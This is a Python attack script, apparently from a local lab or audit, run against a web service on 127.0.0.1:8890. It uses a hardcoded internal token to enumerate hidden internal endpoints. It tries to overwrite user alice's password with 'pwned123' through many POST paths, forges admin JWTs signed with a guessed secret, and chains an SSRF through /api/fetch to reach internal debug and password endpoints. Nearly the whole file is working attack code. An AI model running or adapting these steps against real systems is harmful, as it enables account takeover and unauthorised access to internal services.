import http.client, json, sys

HOST, PORT = "127.0.0.1", 8890
TOK = "internal-service-token-7f2a"

def req(method, path, headers=None, body=None):
    c = http.client.HTTPConnection(HOST, PORT, timeout=8)
    h = {"User-Agent": "audit6914"}
    if headers:
        h.update(headers)
    data = None
    if body is not None:
        data = json.dumps(body).encode()
        h["Content-Type"] = "application/json"
    c.request(method, path, body=data, headers=h)
    r = c.getresponse()
    raw = r.read(600).decode("utf-8", "replace")
    c.close()
    return r.status, raw.replace("\n", " ")[:220]

print("== level ==", req("GET", "/health"))

print("\n== controls ==")
print("debug+token      ", req("GET", "/api/internal/debug", {"X-Internal-Token": TOK}))
print("debug no token   ", req("GET", "/api/internal/debug"))
print("orders/1 no auth ", req("GET", "/api/orders/1"))
print("profile no auth  ", req("GET", "/api/user/profile"))

paths_get = [
    "/api/internal/", "/api/internal/users", "/api/internal/user", "/api/internal/user/alice",
    "/api/internal/users/alice", "/api/internal/user/1", "/api/internal/users/1",
    "/api/internal/user/alice/password", "/api/internal/users/alice/password",
    "/api/internal/user/1/password", "/api/internal/users/1/password",
    "/api/internal/password", "/api/internal/reset", "/api/internal/password/reset",
    "/api/internal/user/password", "/api/internal/setpassword", "/api/internal/chpass",
    "/api/internal/admin/users", "/api/internal/admin", "/api/internal/config",
    "/api/internal/accounts", "/api/internal/account/password", "/api/internal/creds",
    "/api/internal/db", "/api/internal/flag", "/api/internal/orders", "/api/internal/status",
    "/api/internal/health", "/api/internal/version", "/api/internal/token",
    "/api/internal/secret", "/api/internal/env", "/api/internal/logs",
    "/api/admin/users", "/api/admin/user/1/password", "/api/user/password", "/api/password",
]
print("\n== GET /api/internal* with X-Internal-Token ==")
for p in paths_get:
    print("%-42s %s" % (p, req("GET", p, {"X-Internal-Token": TOK})))

paths_post = [
    "/api/internal/user/alice/password", "/api/internal/users/alice/password",
    "/api/internal/user/1/password", "/api/internal/password", "/api/internal/reset",
    "/api/internal/password/reset", "/api/internal/users", "/api/internal/admin/users",
    "/api/admin/users", "/api/admin/user/1/password", "/api/user/password",
    "/api/account/password", "/api/change-password",
]
bodies = [
    {"user_id": "alice", "password": "pwned123"},
    {"username": "alice", "new_password": "pwned123"},
]
print("\n== POST writable-ish paths with token (2 body shapes) ==")
for p in paths_post:
    for b in bodies:
        print("%-40s %-45s %s" % (p, json.dumps(b), req("POST", p, {"X-Internal-Token": TOK}, b)))

print("\n== via SSRF chain (server injects token) ==")
import urllib.parse, base64, hmac, hashlib, time

def b64u(b):
    return base64.urlsafe_b64encode(b).decode().rstrip("=")

def tok(sub, role):
    h = b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps({"sub": sub, "role": role, "tenant": "t0",
                         "exp": int(time.time()) + 3600}, separators=(",", ":")).encode())
    s = b64u(hmac.new(b"attacker-guessed-secret", f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{s}"

J = tok("root", "admin")
print("forged token sanity /api/user/profile:", req("GET", "/api/user/profile", {"Authorization": "Bearer " + J}))
print("forged token sanity /api/orders/3    :", req("GET", "/api/orders/3", {"Authorization": "Bearer " + J}))
for target in ["http://127.0.0.1:8890/api/internal/debug",
               "http://127.0.0.1:8890/api/internal/users",
               "http://127.0.0.1:8890/api/internal/user/alice/password"]:
    q = urllib.parse.quote(target, safe="")
    print(target, req("GET", "/api/fetch?url=" + q, {"Authorization": "Bearer " + J}))
